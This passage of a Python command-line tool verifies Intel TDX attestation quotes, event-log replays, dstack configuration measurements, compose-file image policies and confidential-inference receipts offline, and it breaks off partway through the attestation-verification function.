#!/usr/bin/env python3
"""Verify confidential-inference receipts, Intel TDX attestation reports, and
ADR-0081 signed pin bundles offline, with zero network access.

Formats (auto-detected by detect_format):
  phala_aci:             {attestation, receipt, response_bytes_b64} - Phala/RedPill ACI receipt.
  phala_aci_attestation: {format: "phala_aci_attestation", nonce, report} or raw
                         /v1/aci/attestation response with attestation.evidence.quote.
  near_ai:               {format: "near_ai", request_body_b64, response_body_b64, text,
                          signature, signing_address or signing_public_key_hex,
                          signing_algo: "ed25519"}.

Signed pin bundles (ADR-0081):
  python3 verify.py --verify-pins --signer-key <64-hex> [--min-seq N] pin-bundle.json

Usage:
  python3 verify.py sample-receipt.json
  python3 verify.py fixtures/phala-tdx-attestation-sample.json
  python3 verify.py --verify-quote --collateral fixtures/phala-tdx-collateral-sample.json \\
                    --at-epoch 1798475634 fixtures/phala-tdx-attestation-sample.json
  python3 verify.py --demo-tamper

Default dependency: `cryptography` (Python). Optional: `dcap-qvl` for --dcap-engine dcap-qvl|both.
No network access.
"""
import argparse
import base64
import copy
import hashlib
import json
import math
import os
import re
import stat
import struct
import sys
import textwrap
import time

import dcap

MAX_BUNDLE_BYTES = 10 * 1024 * 1024
PIN_BUNDLE_MAX_BYTES = 512 * 1024
_HEX_RE = re.compile(r"^[0-9a-fA-F]+$")
_HOST_RE = re.compile(r"^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$")
_SIGNER_ID_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._@+-]{0,127}$")

TDX_TEE_TYPE = 0x00000081
MR_CONFIG_V3_DOMAIN = b"dstack-mr-config-v3:\x00"
MR_CONFIG_V3_EVENTS = ("app-id", "instance-id", "gpu-policy-hash", "app-epoch")
KMS_PAYLOAD_BYTES_MAX = 2048

PIN_BUNDLE_SCHEMA = 1
PIN_BUNDLE_DOMAIN = b"hermes-pin-bundle-v1\n"
PIN_BUNDLE_KEYS = frozenset({"schema", "seq", "issued_at", "signer_id", "pins", "sig"})
PIN_SEQ_MAX = 2 ** 53
GUARDRAIL_TCB = frozenset({"UpToDate", "SWHardeningNeeded"})
GUARDRAIL_TLS_PIN = frozenset({"required", "if-published"})
KNOWN_PCCS = frozenset({"https://pccs.phala.network", "https://api.trustedservices.intel.com"})
PIN_ALLOWED_KEYS = frozenset({
    "schema", "gateway", "written_at", "report_data_binding", "allow_tcb_status",
    "reject_advisories", "tls_pin", "tls_ingress_evidence", "extra_tls_spki_sha256",
    "keyset_digests", "pccs_url", "measurements", "compose_policy",
    "compose_policy_candidates", "base_images",
})
PIN_MEASUREMENT_FIELDS = ("mr_td", "rtmr0", "rtmr1", "rtmr2", "rtmr3", "mr_config_id")
PIN_ISSUED_AT_MAX = 1e15
APPROVED_PUBLISHERS = (
    "ghcr.io/dstack-tee/",
    "dstacktee/",
    "ghcr.io/redpill-ai/",
    "ghcr.io/edgelesssys/privatemode/",
    "ghcr.io/phala-network/",
    "prom/",
    "grafana/",
)


def _reject_constant(value):
    raise ValueError(f"non-finite JSON constant: {value}")


def _no_dup_pairs(pairs):
    out = {}
    for k, v in pairs:
        if k in out:
            raise ValueError(f"duplicate JSON key: {k!r}")
        out[k] = v
    return out


def _read_bundle_bytes(path, max_bytes=MAX_BUNDLE_BYTES) -> bytes:
    fd = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0) | getattr(os, "O_NONBLOCK", 0))
    try:
        if not stat.S_ISREG(os.fstat(fd).st_mode):
            raise ValueError("bundle path is not a regular file")
        chunks, total = [], 0
        while True:
            chunk = os.read(fd, min(1024 * 1024, max_bytes + 1 - total))
            if not chunk:
                break
            chunks.append(chunk)
            total += len(chunk)
            if total > max_bytes:
                raise ValueError("bundle exceeds size limit")
        return b"".join(chunks)
    finally:
        os.close(fd)


def _load_bundle_json(path, *, reject_duplicates=True, max_bytes=MAX_BUNDLE_BYTES):
    raw = _read_bundle_bytes(path, max_bytes=max_bytes)
    kwargs = {"parse_constant": _reject_constant}
    if reject_duplicates:
        kwargs["object_pairs_hook"] = _no_dup_pairs
    return json.loads(raw.decode("utf-8"), **kwargs)


def _non_empty_str(v) -> bool:
    return isinstance(v, str) and len(v) > 0


def _decode_b64(val) -> bytes:
    if not isinstance(val, str):
        raise ValueError("base64 field must be a string")
    raw = base64.b64decode(val, validate=True)
    if base64.b64encode(raw).decode("ascii") != val:
        raise ValueError("non-canonical base64 encoding")
    return raw


def _canonical_dumps(obj) -> str:
    if isinstance(obj, dict):
        items = sorted(obj.items(), key=lambda kv: kv[0].encode("utf-16-be"))
        return "{" + ",".join(
            json.dumps(k, ensure_ascii=False, allow_nan=False) + ":" + _canonical_dumps(v)
            for k, v in items
        ) + "}"
    if isinstance(obj, list):
        return "[" + ",".join(_canonical_dumps(v) for v in obj) + "]"
    return json.dumps(obj, ensure_ascii=False, allow_nan=False, separators=(",", ":"))


def canonical_json(obj) -> bytes:
    return _canonical_dumps(obj).encode("utf-8")


def canonical_signing_bytes(receipt: dict) -> bytes:
    """RFC 8785-subset canonical JSON of the receipt with signature.value
    removed (algo/key_id kept)."""
    sig = receipt.get("signature", {}) if isinstance(receipt, dict) else {}
    if not isinstance(sig, dict):
        sig = {}
    for_signing = {**receipt, "signature": {k: v for k, v in sig.items() if k != "value"}}
    return canonical_json(for_signing)


def _ed25519_verify(pub_hex, sig_hex, msg: bytes) -> bool:
    if not (isinstance(pub_hex, str) and len(pub_hex) == 64 and _HEX_RE.match(pub_hex)):
        return False
    if not (isinstance(sig_hex, str) and len(sig_hex) == 128 and _HEX_RE.match(sig_hex)):
        return False
    try:
        from cryptography.hazmat.primitives.asymmetric import ed25519
        pub = ed25519.Ed25519PublicKey.from_public_bytes(bytes.fromhex(pub_hex))
        pub.verify(bytes.fromhex(sig_hex), msg)
        return True
    except Exception:
        return False


def _sha384_hex(data: bytes) -> str:
    return hashlib.sha384(data).hexdigest()


def _strip_0x(val) -> str | None:
    if not isinstance(val, str):
        return None
    s = val[2:] if val.startswith(("0x", "0X")) else val
    if not s or len(s) % 2 != 0 or not _HEX_RE.match(s):
        return None
    return s.lower()


def _quote_bytes(raw_quote) -> bytes:
    if isinstance(raw_quote, (bytes, bytearray)):
        return bytes(raw_quote)
    h = _strip_0x(raw_quote)
    if h is None:
        raise ValueError("quote must be valid even-length hex")
    return bytes.fromhex(h)


def parse_tdx_quote_body(raw_quote) -> dict:
    """Pure-stdlib Intel TDX v4/v5 binary quote body parser.

    Validates the 48-byte header (version 4 or 5, ECDSA attestation key type,
    tee_type == 0x00000081 for Intel TDX) and extracts TD Report 1.0/1.5
    measurements, td_attributes (including debug bit 0), and report_data.
    """
    q = _quote_bytes(raw_quote)
    if len(q) < 48 + 584:
        raise ValueError("TDX quote too short")
    version, att_key_type, tee_type = struct.unpack_from("<HHI", q, 0)
    if version not in (4, 5):
        raise ValueError(f"unsupported TDX quote version: {version}")
    if att_key_type not in (2, 3):
        raise ValueError(f"unsupported TDX attestation key type: {att_key_type}")
    if tee_type != TDX_TEE_TYPE:
        raise ValueError(f"not an Intel TDX quote (tee_type=0x{tee_type:08x})")
    if version == 4:
        body_offset = 48
        body_end = 48 + 584
    else:
        if len(q) < 54:
            raise ValueError("TDX v5 quote too short for body header")
        body_type, body_size = struct.unpack_from("<HI", q, 48)
        if not ((body_type == 2 and body_size == 584) or (body_type == 3 and body_size == 648)):
            raise ValueError(f"unsupported TDX v5 body_type={body_type} body_size={body_size}")
        body_offset = 54
        body_end = 54 + body_size
        if len(q) < body_end:
            raise ValueError("TDX v5 quote truncated before body end")
    if len(q) < body_end + 4:
        raise ValueError("TDX quote missing signature data length")
    sig_len = struct.unpack_from("<I", q, body_end)[0]
    if sig_len < 64:
        raise ValueError(f"TDX quote signature data too short: {sig_len}")
    if len(q) < body_end + 4 + sig_len:
        raise ValueError("TDX quote truncated inside signature data")
    trailing = q[body_end + 4 + sig_len:]
    if trailing and any(b != 0 for b in trailing):
        raise ValueError("TDX quote carries non-zero trailing bytes after signature data")
    body = q[body_offset:body_offset + 584]
    td_attributes = int.from_bytes(body[120:128], "little")
    return {
        "version": version,
        "att_key_type": att_key_type,
        "tee_type": tee_type,
        "td_attributes": td_attributes,
        "td_attributes_hex": body[120:128].hex(),
        "debug": bool(body[120] & 0x01),
        "xfam": body[128:136].hex(),
        "mr_td": body[136:184].hex(),
        "mr_config_id": body[184:232].hex(),
        "mr_owner": body[232:280].hex(),
        "mr_owner_config": body[280:328].hex(),
        "rtmr0": body[328:376].hex(),
        "rtmr1": body[376:424].hex(),
        "rtmr2": body[424:472].hex(),
        "rtmr3": body[472:520].hex(),
        "report_data": body[520:584].hex(),
    }


def detect_format(bundle) -> str:
    if not isinstance(bundle, dict):
        raise ValueError("bundle must be a JSON object")
    fmt = bundle.get("format")
    if fmt == "near_ai":
        return "near_ai"
    if fmt == "phala_aci_attestation":
        if isinstance(bundle.get("report"), dict) and isinstance(bundle["report"].get("attestation"), dict):
            return "phala_aci_attestation"
        raise ValueError("malformed phala_aci_attestation bundle")
    if isinstance(bundle.get("attestation"), dict) and isinstance(bundle.get("receipt"), dict) \
            and "response_bytes_b64" in bundle:
        return "phala_aci"
    if isinstance(bundle.get("attestation"), dict) \
            and isinstance(bundle["attestation"].get("evidence"), dict) \
            and "quote" in bundle["attestation"]["evidence"] \
            and "receipt" not in bundle:
        return "phala_aci_attestation"
    if fmt:
        raise ValueError(f"unknown format: {fmt}")
    raise ValueError("unrecognized receipt bundle format")


def receipt_id_of(fmt, bundle):
    try:
        if fmt == "phala_aci":
            return bundle["receipt"].get("receipt_id")
        if fmt == "phala_aci_attestation":
            return None
        return bundle.get("receipt_id")
    except Exception:
        return None


def _compose_text_and_obj(container):
    raw = container.get("app_compose")
    if isinstance(raw, str):
        try:
            parsed = json.loads(raw, parse_constant=_reject_constant, object_pairs_hook=_no_dup_pairs)
        except Exception:
            return raw, None
        return raw, parsed if isinstance(parsed, dict) else None
    if isinstance(raw, dict):
        try:
            return canonical_json(raw).decode("utf-8"), raw
        except Exception:
            return None, None
    return None, None


def _is_empty_script(val) -> bool:
    if val is None or val == "":
        return True
    if isinstance(val, list) and len(val) == 0:
        return True
    return False


def _compose_policy_ok(compose, allowed_publishers=None) -> bool:
    if not isinstance(compose, dict):
        return False
    if compose.get("public_logs") is not False:
        return False
    if not _is_empty_script(compose.get("pre_launch_script")):
        return False
    if not _is_empty_script(compose.get("init_script")):
        return False
    if compose.get("kms_enabled") is not True:
        return False
    if "gateway_enabled" in compose and compose.get("gateway_enabled") is not True:
        return False
    if bool(compose.get("local_key_provider_enabled", False)) is not False:
        return False
    dcf = compose.get("docker_compose_file")
    if not isinstance(dcf, str):
        return False
    images = []
    for line in dcf.splitlines():
        code = line.split("#", 1)[0]
        stripped = code.strip()
        if not stripped:
            continue
        if re.match(r"^include\s*:", code):
            return False
        if re.match(r"^\s*(?:build|extends|dockerfile_inline)\s*:", code):
            return False
        if re.search(r"\{[^}]*\bimage\s*:", code):
            return False
        m = re.match(r"^\s*image\s*:\s*[\"']?([^\"'\s]+)[\"']?\s*$", code)
        if m:
            img_val = m.group(1)
            if img_val.startswith(("*", "&")) or "${" in img_val:
                return False
            images.append(img_val)
        elif re.match(r"^\s*image\s*:", code):
            return False
    if not images:
        return False
    for img in images:
        if "@sha256:" not in img:
            return False
        suffix = img.rsplit("@sha256:", 1)[1]
        if len(suffix) != 64 or not _HEX_RE.match(suffix):
            return False
        if allowed_publishers and not any(img.startswith(p) for p in allowed_publishers):
            return False
    return True


def _extract_gateway_config(dcf: str):
    """Extract the unique embedded JSON object from top-level configs.gateway-config.content.
    Rejects duplicate configs: sections, duplicate gateway-config: keys anywhere,
    external file: configs, and non-literal content."""
    lines = dcf.splitlines()
    top_configs_count = 0
    gw_matches = []
    current_top = None
    i = 0
    while i < len(lines):
        ln = lines[i]
        stripped = ln.strip()
        if not stripped or stripped.startswith("#"):
            i += 1
            continue
        indent = len(ln) - len(ln.lstrip(" "))
        if indent == 0:
            m_top = re.match(r"^([A-Za-z0-9_.-]+)\s*:", ln)
            current_top = m_top.group(1) if m_top else None
            if current_top == "configs":
                top_configs_count += 1
        elif re.match(r"^\s+gateway-config\s*:\s*(?:#.*)?$", ln):
            gw_matches.append((i, indent, current_top))
        i += 1
    if top_configs_count != 1 or len(gw_matches) != 1:
        return None
    gw_idx, gw_indent, gw_top = gw_matches[0]
    if gw_top != "configs":
        return None
    # Collect direct children of gateway-config until indent <= gw_indent.
    content_blocks = []
    k = gw_idx + 1
    while k < len(lines):
        ln = lines[k]
        if ln.strip() == "" or ln.lstrip(" ").startswith("#"):
            k += 1
            continue
        ind = len(ln) - len(ln.lstrip(" "))
        if ind <= gw_indent:
            break
        code = ln.split("#", 1)[0]
        if re.match(r"^\s*file\s*:", code):
            return None
        m = re.match(r"^(\s+)content\s*:\s*\|[-+]?\s*(?:#.*)?$", ln)
        if m and len(m.group(1)) > gw_indent:
            base_indent = len(m.group(1))
            block = []
            k += 1
            while k < len(lines):
                bln = lines[k]
                if bln.strip() == "":
                    block.append("")
                    k += 1
                    continue
                bind = len(bln) - len(bln.lstrip(" "))
                if bind <= base_indent:
                    break
                block.append(bln)
                k += 1
            content_blocks.append((gw_idx, k, block))
            continue
        elif re.match(r"^\s*content\s*:", code):
            return None
        k += 1
    if len(content_blocks) != 1:
        return None
    _, _, block = content_blocks[0]
    try:
        parsed = json.loads(textwrap.dedent("\n".join(block)),
                            parse_constant=_reject_constant,
                            object_pairs_hook=_no_dup_pairs)
        return parsed if isinstance(parsed, dict) else None
    except Exception:
        return None


def _safe_cert_path(path) -> bool:
    return (isinstance(path, str) and path.startswith("/evidences/")
            and path.endswith(".pem") and ".." not in path and "\x00" not in path)


def _hostname_tee_policy_ok(compose, hostname) -> bool:
    if not isinstance(compose, dict) or not isinstance(hostname, str):
        return False
    host = hostname.strip().lower()
    if not _HOST_RE.fullmatch(host):
        return False
    dcf = compose.get("docker_compose_file")
    if not isinstance(dcf, str):
        return False
    cfg = _extract_gateway_config(dcf)
    if not isinstance(cfg, dict):
        return False
    # 1. Host must be declared as a served TLS domain in gateway-config with a safe /evidences/*.pem path.
    tls = cfg.get("tls")
    if not isinstance(tls, dict) or not isinstance(tls.get("domain_certificates"), list):
        return False
    served = {
        str(ent.get("domain", "")).strip().lower()
        for ent in tls["domain_certificates"]
        if isinstance(ent, dict) and _non_empty_str(ent.get("domain"))
        and _safe_cert_path(ent.get("certificate_path"))
    }
    if host not in served:
        return False
    # 2. Check allow_non_tee_domains and tee_only_domains (null fails closed!).
    mw = cfg.get("middleware")
    if mw is not None and not isinstance(mw, dict):
        return False
    for scope in (cfg, mw or {}):
        if "allow_non_tee_domains" in scope:
            non_tee = scope["allow_non_tee_domains"]
            if not isinstance(non_tee, list):
                return False
            for d in non_tee:
                if not isinstance(d, str):
                    return False
                dl = d.strip().lower()
                if dl == host or dl == "*":
                    return False
        if "tee_only_domains" in scope:
            tee_only = scope["tee_only_domains"]
            if not isinstance(tee_only, list):
                return False
            norms = {d.strip().lower() for d in tee_only if isinstance(d, str)}
            if host not in norms and "*" not in norms:
                return False
    # 3. Guard against allow_non_tee_domains smuggled via env var or another config block.
    for line in dcf.splitlines():
        code = line.split("#", 1)[0]
        if "allow_non_tee_domains" in code.lower():
            if not re.match(r'^\s*"allow_non_tee_domains"\s*:\s*\[', code):
                return False
    return True


def _parse_event_log(raw_log):
    if isinstance(raw_log, str):
        try:
            raw_log = json.loads(raw_log, parse_constant=_reject_constant)
        except Exception:
            return None
    if not isinstance(raw_log, list):
        return None
    return raw_log


def _replay_rtmr3(raw_log, expected_rtmr3: str, compose_text):
    """Replay IMR 3 event log, verify every event digest (V1/V2 + colon rule),
    verify replayed digest matches expected_rtmr3, and verify compose-hash
    matches compose_text. Returns (ok, events_by_name)."""
    events_raw = _parse_event_log(raw_log)
    if events_raw is None:
        return False, {}
    events = [e for e in events_raw if isinstance(e, dict) and type(e.get("imr")) is int and e.get("imr") == 3]
    if not events:
        return False, {}
    acc = bytes(48)
    by_name = {}
    for e in events:
        et, name, payload, digest = e.get("event_type"), e.get("event"), e.get("event_payload"), e.get("digest")
        if type(et) is not int or et < 0 or et > 0xFFFFFFFF or not isinstance(name, str) or not isinstance(digest, str):
            return False, {}
        if len(digest) != 96 or not _HEX_RE.match(digest):
            return False, {}
        if payload is None:
            payload = ""
        elif not isinstance(payload, str):
            return False, {}
        try:
            payload_bytes = bytes.fromhex(payload)
        except ValueError:
            return False, {}
        if payload and payload_bytes.hex() != payload.lower():
            return False, {}
        v1 = _sha384_hex(struct.pack("<I", et) + b":" + name.encode("utf-8") + b":" + payload_bytes)
        v2 = _sha384_hex(canonical_json({"name": name, "payload": payload_bytes.hex(), "type": et}))
        dl = digest.lower()
        if dl not in (v1, v2):
            return False, {}
        if dl != v2 and ":" in name:
            return False, {}
        by_name.setdefault(name, []).append(payload_bytes.hex())
        acc = hashlib.sha384(acc + bytes.fromhex(digest)).digest()
    if acc.hex() != str(expected_rtmr3 or "").lower():
        return False, {}
    compose_hashes = by_name.get("compose-hash", [])
    if not compose_hashes or len(set(compose_hashes)) != 1:
        return False, {}
    if not isinstance(compose_text, str):
        return False, {}
    if compose_hashes[0] != hashlib.sha256(compose_text.encode("utf-8")).hexdigest():
        return False, {}
    return True, by_name


def _manifest_version(compose: dict) -> int:
    v = compose.get("manifest_version")
    if isinstance(v, bool):
        return 0
    if isinstance(v, int):
        return v
    if isinstance(v, str) and v.isascii() and v.isdigit() and len(v) <= 9:
        return int(v)
    return 0


def _mr_config_id_ok(mr_config_id, compose_text, compose_obj, rtmr3_ok: bool, events_by_name: dict) -> bool:
    """Verify dstack mr_config_id for BOTH 0x01 (dstack v0.5) and 0x03
    (MrConfigV3, dstack v0.6). Any other version byte fails closed."""
    if not isinstance(mr_config_id, str) or len(mr_config_id) != 96 or not _HEX_RE.match(mr_config_id):
        return False
    if not isinstance(compose_text, str):
        return False
    got = mr_config_id.lower()
    if got[:2] == "01":
        expected = "01" + hashlib.sha256(compose_text.encode("utf-8")).hexdigest() + "00" * 15
        return got == expected
    if got[:2] != "03":
        return False
    # 0x03 (MrConfigV3): rebuild strictly from RTMR3-bound events + compose.
    if not rtmr3_ok or not isinstance(compose_obj, dict):
        return False
    kp_list = events_by_name.get("key-provider", [])
    if len(kp_list) != 1 or not (0 < len(kp_list[0]) <= 2 * KMS_PAYLOAD_BYTES_MAX):
        return False
    try:
        kp_doc = json.loads(bytes.fromhex(kp_list[0]).decode("utf-8"), parse_constant=_reject_constant)
    except Exception:
        return False
    if not isinstance(kp_doc, dict) or not _non_empty_str(kp_doc.get("name")) \
            or not isinstance(kp_doc.get("id", ""), str):
        return False
    kp_name = kp_doc["name"]
    kp_id_raw = kp_doc.get("id", "")
    if kp_id_raw:
        kp_id = _strip_0x(kp_id_raw) if not kp_id_raw.startswith(("0x", "0X")) else None
        if kp_id is None:
            return False
    else:
        kp_id = ""
    want_kp = compose_obj.get("key_provider")
    if want_kp is not None and want_kp != kp_name:
        return False
    if want_kp is None and compose_obj.get("kms_enabled") is True and kp_name != "kms":
        return False
    cid = compose_obj.get("key_provider_id")
    if cid:
        if not isinstance(cid, str) or cid.startswith(("0x", "0X")):
            return False
        cid_hex = _strip_0x(cid)
        if cid_hex is None or cid_hex != kp_id:
            return False
    one = {}
    for ev_name in MR_CONFIG_V3_EVENTS:
        vals = events_by_name.get(ev_name, [])
        if len(vals) > 1:
            return False
        one[ev_name] = vals[0] if vals else ""
    if one["app-epoch"] and len(one["app-epoch"]) != 8:
        return False
    ch = hashlib.sha256(compose_text.encode("utf-8")).hexdigest()
    doc = {"version": 3, "compose_hash": ch, "key_provider": kp_name}
    if one["app-id"]:
        doc["app_id"] = one["app-id"]
    if one["instance-id"]:
        doc["instance_id"] = one["instance-id"]
    if cid:
        doc["key_provider_id"] = kp_id
    if _manifest_version(compose_obj) >= 3:
        inits = compose_obj.get("init_script")
        if inits is None:
            inits = []
        if not isinstance(inits, list) or not all(isinstance(s, str) for s in inits):
            return False
        try:
            doc["init_script_hashes"] = [hashlib.sha256(s.encode("utf-8")).hexdigest() for s in inits]
        except UnicodeEncodeError:
            return False
    gpus = [None] + ([one["gpu-policy-hash"]] if one["gpu-policy-hash"] else [])
    epochs = [None] + ([int.from_bytes(bytes.fromhex(one["app-epoch"]), "big")]
                       if len(one["app-epoch"]) == 8 else [])
    for gpu in gpus:
        for epoch in epochs:
            d = dict(doc)
            if gpu is not None:
                d["gpu_policy_hash"] = gpu
            if epoch is not None:
                d["app_epoch"] = epoch
            jcs = json.dumps(d, separators=(",", ":"), sort_keys=True, allow_nan=False).encode("utf-8")
            cand = "03" + hashlib.sha256(MR_CONFIG_V3_DOMAIN + jcs).hexdigest() + "00" * 15
            if got == cand:
                return True
    return False


def _verify_dcap_offline(raw_quote, collateral_path=None, at_epoch=None, *,
                         collateral_text=None, dcap_engine="native") -> tuple[bool, dict | None]:
    if dcap_engine not in ("native", "dcap-qvl", "both"):
        raise ValueError(f"unknown dcap_engine: {dcap_engine!r}")
    if collateral_text is None:
        if not collateral_path:
            raise ValueError("--collateral <path> is required for offline --verify-quote")
        try:
            collateral_text = _read_bundle_bytes(collateral_path).decode("utf-8")
        except Exception:
            return False, None
    q = _quote_bytes(raw_quote)
    now = int(time.time()) if at_epoch is None else int(at_epoch)

    native_res = None
    native_ok = False
    if dcap_engine in ("native", "both"):
        try:
            native_res = dcap.verify_tdx_quote_native(q, collateral_text, now)
            native_ok = (native_res["tcb_status"] in GUARDRAIL_TCB and len(native_res["advisory_ids"]) == 0)
        except Exception:
            native_res = None
            native_ok = False
        if dcap_engine == "native":
            return native_ok, native_res

    try:
        import dcap_qvl
    except ImportError as exc:
        raise RuntimeError(f"dcap-qvl is required for --dcap-engine {dcap_engine} (pip install dcap-qvl)") from exc
    qvl_res = None
    qvl_ok = False
    try:
        col = dcap_qvl.QuoteCollateralV3.from_json(collateral_text)
        res = dcap_qvl.verify(q, col, now)
        status = getattr(res, "status", None)
        advisories = getattr(res, "advisory_ids", None)
        if isinstance(status, str) and isinstance(advisories, list):
            qvl_res = {"engine": "dcap-qvl", "tcb_status": status, "advisory_ids": sorted(advisories)}
            qvl_ok = status in GUARDRAIL_TCB and len(advisories) == 0
    except Exception:
        qvl_res = None
        qvl_ok = False

    if dcap_engine == "dcap-qvl":
        return qvl_ok, qvl_res
    # differential oracle mode ("both"): both independent engines must pass AND agree.
    agreed = (
        native_ok and qvl_ok and native_res is not None and qvl_res is not None
        and native_res["tcb_status"] == qvl_res["tcb_status"]
        and native_res["advisory_ids"] == qvl_res["advisory_ids"]
    )
    merged = dict(native_res) if native_res is not None else (dict(qvl_res) if qvl_res is not None else None)
    if merged is not None:
        merged["engine"] = "both"
        merged["differential_oracle_agreed"] = agreed
    return agreed, merged


def _check_tls_spki_binding(ev, pin_tls_spki, target_host=None) -> bool:
    if not _valid_pin_key(pin_tls_spki) or not isinstance(ev, dict):
        return False
    tb = ev.get("downstream_tls_binding")
    if not isinstance(tb, dict):
        return False
    spki = tb.get("spki_sha256")
    if not _valid_pin_key(spki) or spki.lower() != pin_tls_spki.lower():
        return False
    if target_host is not None:
        dom = tb.get("domain")
        if not isinstance(dom, str) or dom.strip().lower() != target_host.strip().lower():
            return False
    return True


def _check_key_custody_consistent(ev, att) -> bool:
    kc = ev.get("key_custody") if isinstance(ev, dict) else None
    ks = att.get("workload_keyset") if isinstance(att, dict) else None
    if not isinstance(kc, dict) or not isinstance(ks, dict):
        return False
    kc_keys = kc.get("keys")
    rs_keys = ks.get("receipt_signing_keys")
    if not isinstance(kc_keys, list) or not isinstance(rs_keys, list):
        return False
    kc_rcpt = [k.get("public_key", "").lower() for k in kc_keys
               if isinstance(k, dict) and k.get("role") == "receipt" and _valid_pin_key(k.get("public_key"))]
    ks_entries = [k for k in rs_keys if isinstance(k, dict) and k.get("algo") == "ed25519"
                  and _non_empty_str(k.get("key_id")) and _valid_pin_key(k.get("public_key"))]
    if len(ks_entries) != len(rs_keys):
        return False
    ks_ids = [k["key_id"] for k in ks_entries]
    ks_rcpt = [k["public_key"].lower() for k in ks_entries]
    if len(ks_ids) != len(set(ks_ids)) or len(ks_rcpt) != len(set(ks_rcpt)):
        return False
    if len(kc_rcpt) != len(set(kc_rcpt)):
        return False
    return bool(kc_rcpt) and set(kc_rcpt) == set(ks_rcpt)


def _build_appraisal(parsed_quote, mr_config_version=None, ev=None, dcap_info=None) -> dict | None:
    if not isinstance(parsed_quote, dict) and dcap_info is None:
        return None
    out = {}
    if isinstance(parsed_quote, dict):
        out["quote_version"] = parsed_quote["version"]
        out["mr_td"] = parsed_quote["mr_td"]
        out["mr_config_id_version"] = mr_config_version
        out["rtmr0"] = parsed_quote["rtmr0"]
        out["rtmr1"] = parsed_quote["rtmr1"]
        out["rtmr2"] = parsed_quote["rtmr2"]
        out["rtmr3"] = parsed_quote["rtmr3"]
    if isinstance(ev, dict) and isinstance(ev.get("downstream_tls_binding"), dict):
        spki = ev["downstream_tls_binding"].get("spki_sha256")
        if _valid_pin_key(spki):
            out["tls_spki_sha256"] = spki.lower()
    if dcap_info is not None:
        out["dcap"] = dcap_info
    return out or None


def _check_boot_registers(parsed_quote, pin_boot_registers) -> bool:
    if not isinstance(pin_boot_registers, str) or not isinstance(parsed_quote, dict):
        return False
    parts = pin_boot_registers.split(":")
    if len(parts) != 4:
        return False
    for p in parts:
        if len(p) != 96 or not _HEX_RE.match(p):
            return False
    want = [p.lower() for p in parts]
    got = [parsed_quote["mr_td"], parsed_quote["rtmr0"], parsed_quote["rtmr1"], parsed_quote["rtmr2"]]
    return want == got


def _check_report_data_binding(parsed_quote, keyset_digest, nonce, ev=None, att=None) -> bool:
    if not isinstance(parsed_quote, dict) or not _non_empty_str(keyset_digest):
        return False
    if not isinstance(nonce, str):
        return False
    nh = _strip_0x(nonce) if not nonce.startswith(("0x", "0X")) else None
    if nh is None or len(nh) < 64:
        return False
    stmt = canonical_json({"keyset_digest": keyset_digest, "nonce": nh, "purpose": "aci.report_data.v1"})
    digest32 = hashlib.sha256(stmt).hexdigest()
    expected = digest32 + "00" * 32
    if parsed_quote["report_data"] != expected:
        return False
    if isinstance(ev, dict) and "quote_report_data" in ev and ev["quote_report_data"] is not None:
        qrd = _strip_0x(ev["quote_report_data"])
        if qrd != expected:
            return False
    if isinstance(att, dict) and "report_data" in att and att["report_data"] is not None:
        ard = _strip_0x(att["report_data"])
        if ard not in (digest32, expected):
            return False
    return True


def _verify_phala_aci_attestation(bundle, *, nonce=None, hostname=None, pin_boot_registers=None,
                                  pin_keyset=None, pin_tls_spki=None, allowed_publishers=None,
                                  verify_quote=False, collateral_path=None, collateral_text=None,
                                  at_epoch=None, dcap_engine="native") -> tuple[dict, dict | None]:
    is_wrapped = bundle.get("format") == "phala_aci_attestation"
    report = bundle["report"] if is_wrapped else bundle
    att = report.get("attestation")
    if not isinstance(att, dict):
        raise ValueError("attestation must be a JSON object")
    ev = att.get("evidence")
    if not isinstance(ev, dict) or "quote" not in ev:
        raise ValueError("attestation.evidence.quote is required")
    checks = {}
    parsed_quote = None
    try:
        parsed_quote = parse_tdx_quote_body(ev["quote"])
        checks["tdx_quote_parsed"] = True
    except Exception:
        checks["tdx_quote_parsed"] = False
    checks["tdx_not_debug"] = bool(parsed_quote and not parsed_quote["debug"])

    kd = report.get("workload_keyset_digest")
    if isinstance(att.get("workload_keyset"), dict) and _non_empty_str(kd):
        try:
            checks["keyset_digest"] = ("sha256:" + hashlib.sha256(canonical_json(att["workload_keyset"])).hexdigest()) == kd
        except Exception:
            checks["keyset_digest"] = False
    else:
        checks["keyset_digest"] = False

    bundle_nonce = bundle.get("nonce") if is_wrapped else None
    if nonce is not None:
        if isinstance(bundle_nonce, str) and bundle_nonce.lower() != nonce.lower():
            checks["report_data_binding"] = False
        else:
            checks["report_data_binding"] = _check_report_data_binding(parsed_quote, kd, nonce, ev=ev, att=att)
    elif bundle_nonce is not None:
        checks["report_data_binding"] = _check_report_data_binding(parsed_quote, kd, bundle_nonce, ev=ev, att=att)
    else:
        checks["report_data_binding"] = False

    text, parsed_compose = _compose_text_and_obj(ev)
    rtmr3_ok, events_by_name = (
        _replay_rtmr3(ev.get("event_log"), parsed_quote["rtmr3"], text)
        if parsed_quote else (False, {})
    )
    checks["rtmr3_replay"] = rtmr3_ok
    mr_ok = bool(
        parsed_quote and _mr_config_id_ok(parsed_quote["mr_config_id"], text, parsed_compose, rtmr3_ok, events_by_name)
    )
    checks["mr_config_id"] = mr_ok
    mr_ver = None
    if mr_ok and parsed_quote:
        mr_ver = "v1" if parsed_quote["mr_config_id"].startswith("01") else ("v3" if parsed_quote["mr_config_id"].startswith("03") else None)
    checks["compose_policy"] = bool(parsed_quote) and _compose_policy_ok(parsed_compose, allowed_publishers)

    target_host = hostname if hostname is not None else (bundle.get("hostname") if is_wrapped else None)
    if target_host is not None:
        checks["hostname_tee_policy"] = bool(parsed_quote) and _hostname_tee_policy_ok(parsed_compose, target_host)

    if "key_custody" in ev and ev["key_custody"] is not None:
        checks["key_custody_consistent"] = bool(parsed_quote) and _check_key_custody_consistent(ev, att)

    if pin_tls_spki is not None:
        checks["pinned_tls_spki"] = bool(parsed_quote) and _check_tls_spki_binding(ev, pin_tls_spki, target_host=target_host)

    if pin_boot_registers is not None:
        checks["pinned_boot_registers"] = _check_boot_registers(parsed_quote, pin_boot_registers)
    if pin_keyset is not None:
        checks["pinned_keyset"] = bool(_non_empty_str(pin_keyset) and kd == pin_keyset)
    dcap_info = None
    if verify_quote:
        if parsed_quote:
            dcap_ok, dcap_info = _verify_dcap_offline(
